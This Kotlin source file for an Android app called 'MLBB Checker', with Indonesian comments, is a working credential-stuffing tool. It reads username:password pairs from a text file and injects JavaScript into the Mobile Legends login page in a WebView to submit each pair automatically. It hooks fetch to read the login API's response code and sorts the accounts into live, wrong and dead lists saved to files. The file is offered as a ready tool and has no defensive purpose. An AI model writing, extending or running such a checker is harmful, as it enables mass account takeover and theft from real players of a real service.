package com.example.mlbbchecker

import android.app.Activity
import android.content.Intent
import android.net.Uri
import android.os.Bundle
import android.webkit.*
import android.widget.Toast
import androidx.activity.result.contract.ActivityResultContracts
import java.io.File
import java.io.InputStreamReader

class MainActivity : Activity() {
    private lateinit var webView: WebView
    private val queue = ArrayDeque<Pair<String, String>>()
    private var busy = false
    private val live = mutableListOf<String>()
    private val wrong = mutableListOf<String>()
    private val die = mutableListOf<String>()
    private var currentEntry: String = ""

    // Modern launcher — nggak bikin FC
    private val filePickerLauncher = registerForActivityResult(
        ActivityResultContracts.GetContent()
    ) { uri: Uri? ->
        if (uri != null) {
            try {
                loadFromUri(uri)
            } catch (e: Exception) {
                Toast.makeText(this, "Gagal baca file: ${e.message}", Toast.LENGTH_LONG).show()
            }
        }
    }

    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        webView = WebView(this); setContentView(webView)
        webView.settings.apply {
            javaScriptEnabled = true
            domStorageEnabled = true
            userAgentString = "Mozilla/5.0 (Linux; Android 14; TECNO AE10 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/159.0.8154.107 Mobile Safari/537.36;UniWebView;mtakit"
        }
        webView.addJavascriptInterface(Bridge(), "AndroidBridge")
        webView.webViewClient = object : WebViewClient() {
            override fun onPageFinished(v: WebView?, url: String?) {
                v?.evaluateJavascript(JS_INJECT, null)
                if (url?.contains("login-new") == true && queue.isEmpty() && !busy) {
                    v?.loadUrl("javascript:document.body.innerHTML='<div style=\"padding:30px;text-align:center;background:#1a1a1a;color:#fff;font-family:monospace;\"><h2 style=\"color:#0f0\">MLBB Checker</h2><p>Pilih file list.txt dari HP kamu</p><button id=\"pickBtn\" style=\"padding:15px 30px;font-size:18px;background:#007bff;color:#fff;border:none;border-radius:8px;\">PILIH FILE</button></div><script>document.getElementById(\"pickBtn\").onclick=function(){AndroidBridge.pickFile();}</script>'")
                }
            }
        }
        webView.loadUrl("https://mtacc.mobilelegends.com/v3.0/inapp/login-new")
    }

    // Dipanggil dari JS via Bridge
    fun doPickFile() {
        try {
            // "text/plain" — biar cuma file .txt yang muncul
            filePickerLauncher.launch("text/plain")
        } catch (e: Exception) {
            Toast.makeText(this, "Gagal buka file picker: ${e.message}", Toast.LENGTH_LONG).show()
        }
    }

    private fun loadFromUri(uri: Uri) {
        try {
            val inputStream = contentResolver.openInputStream(uri) ?: return
            val reader = InputStreamReader(inputStream)
            val lines = reader.readLines()
            reader.close()
            inputStream.close()

            lines.filter { ":" in it && !it.startsWith("#") }.forEach {
                val p = it.split(":", limit = 2)
                if (p.size == 2 && p[0].isNotBlank() && p[1].isNotBlank()) {
                    queue.add(p[0] to p[1])
                }
            }

            if (queue.isEmpty()) {
                Toast.makeText(this, "File kosong atau format salah! (harus username:password)", Toast.LENGTH_LONG).show()
                return
            }

            Toast.makeText(this, "${queue.size} akun dimuat. Mulai checking...", Toast.LENGTH_SHORT).show()
            next()
        } catch (e: Exception) {
            Toast.makeText(this, "Error baca file: ${e.message}", Toast.LENGTH_LONG).show()
        }
    }

    private fun next() {
        val item = queue.removeFirstOrNull() ?: return selesai()
        busy = true
        currentEntry = "${item.first}:${item.second}"
        val esc = { s: String -> s.replace("\\", "\\\\").replace("'", "\\'") }
        webView.evaluateJavascript("doLogin('${esc(item.first)}','${esc(item.second)}')", null)
    }

    private fun selesai() {
        val dir = getExternalFilesDir(null)
        mapOf("live.txt" to live, "wrong.txt" to wrong, "die.txt" to die).forEach { (n, l) ->
            if (l.isNotEmpty()) File(dir, n).writeText(l.joinToString("\n"))
        }
        runOnUiThread {
            webView.loadUrl("""javascript:document.body.innerHTML='<div style="padding:20px;background:#1a1a1a;color:#fff;font-family:monospace;"><h2 style="color:#0f0">SELESAI!</h2><p>LIVE: ${live.size}</p><p>WRONG: ${wrong.size}</p><p>DIE: ${die.size}</p><p style="color:#aaa;margin-top:20px;">File hasil disimpan di folder Android/data/com.example.mlbbchecker/files/</p></div>'""")
        }
    }

    inner class Bridge {
        @JavascriptInterface fun onResult(json: String) {
            runOnUiThread {
                val acc = Regex("\"acc\":\"([^\"]*)\"").find(json)?.groupValues?.get(1) ?: "?"
                val code = Regex("\"code\":(\\d+)").find(json)?.groupValues?.get(1)?.toIntOrNull() ?: -1
                val entry = currentEntry
                when {
                    code == 0 || code == 1086 -> live.add(entry)
                    code == 1002 -> wrong.add(entry)
                    code == 1001 -> die.add(entry)
                }
                busy = false
                next()
            }
        }

        @JavascriptInterface fun pickFile() {
            runOnUiThread { doPickFile() }
        }
    }

    companion object {
        private val JS_INJECT = """
const OF=window.fetch; window.fetch=async(...a)=>{
  const r=await OF(...a);
  if(String(a[0]).includes('accountmtapi')){
    try{const d=await r.clone().json(); AndroidBridge.onResult(JSON.stringify({acc:window.__acc,code:d.code,msg:d.message}));}catch(e){}
  } return r;
};
const setVal=(el,v)=>{
  Object.getOwnPropertyDescriptor(Object.getPrototypeOf(el),'value').set.call(el,v);
  el.dispatchEvent(new Event('input',{bubbles:true}));
  el.dispatchEvent(new Event('change',{bubbles:true}));
};
function doLogin(acc,pwd,t){ t=t||0; window.__acc=acc;
  const ins=[...document.querySelectorAll('input')];
  const p=ins.find(i=>i.type==='password'), u=ins.find(i=>i.type!=='password');
  if(!u||!p){ if(t<20) setTimeout(()=>doLogin(acc,pwd,t+1),300); else AndroidBridge.onResult(JSON.stringify({acc,code:-1})); return; }
  setVal(u,acc); setVal(p,pwd);
  const btn=[...document.querySelectorAll('button,div,span,a')].find(b=>/login/i.test(b.textContent)&&b.offsetParent);
  if(btn) btn.click(); else if(u.form) u.form.requestSubmit();
  setTimeout(()=>{ if(window.__acc===acc) AndroidBridge.onResult(JSON.stringify({acc,code:-1})); },8000);
}
""".trimIndent()
    }
}
